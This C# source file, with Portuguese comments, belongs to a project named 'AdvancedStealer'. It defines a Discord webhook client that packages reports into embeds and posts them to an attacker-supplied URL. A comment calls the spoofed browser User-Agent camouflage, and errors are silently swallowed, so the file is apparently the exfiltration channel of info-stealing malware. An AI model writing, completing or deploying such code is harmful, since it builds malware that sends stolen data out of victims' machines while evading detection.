using System;
using System.Net;
using System.Text;

namespace AdvancedStealer.Utils
{
    public class WebhookClient
    {
        private readonly string _url;

        public WebhookClient(string url)
        {
            _url = url;
        }

        public void SendEmbed(string title, string description, string colorHex = "FF0000")
        {
            try
            {
                // Conversão de Hex para Decimal para o Discord
                int color = Convert.ToInt32(colorHex, 16);
                
                // Montagem manual do JSON para evitar dependências externas
                StringBuilder json = new StringBuilder();
                json.Append("{");
                json.Append("\"embeds\": [");
                json.Append("{");
                json.Append($"\"title\": \"{EscapeJson(title)}\",");
                json.Append($"\"description\": \"{EscapeJson(description)}\",");
                json.Append($"\"color\": {color},");
                json.Append("\"footer\": { \"text\": \"System Report\" },");
                json.Append($"\"timestamp\": \"{DateTime.UtcNow:yyyy-MM-ddTHH:mm:ssZ}\"");
                json.Append("}");
                json.Append("]");
                json.Append("}");

                using (WebClient wc = new WebClient())
                {
                    // Camuflagem de User-Agent para parecer um navegador real
                    wc.Headers.Add("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36");
                    wc.UploadString(_url, "POST", json.ToString());
                }
            }
            catch { }
        }

        private string EscapeJson(string text)
        {
            if (string.IsNullOrEmpty(text)) return "";
            return text.Replace("\\", "\\\\").Replace("\"", "\\\"").Replace("\n", "\\n").Replace("\r", "\\r");
        }
    }
}
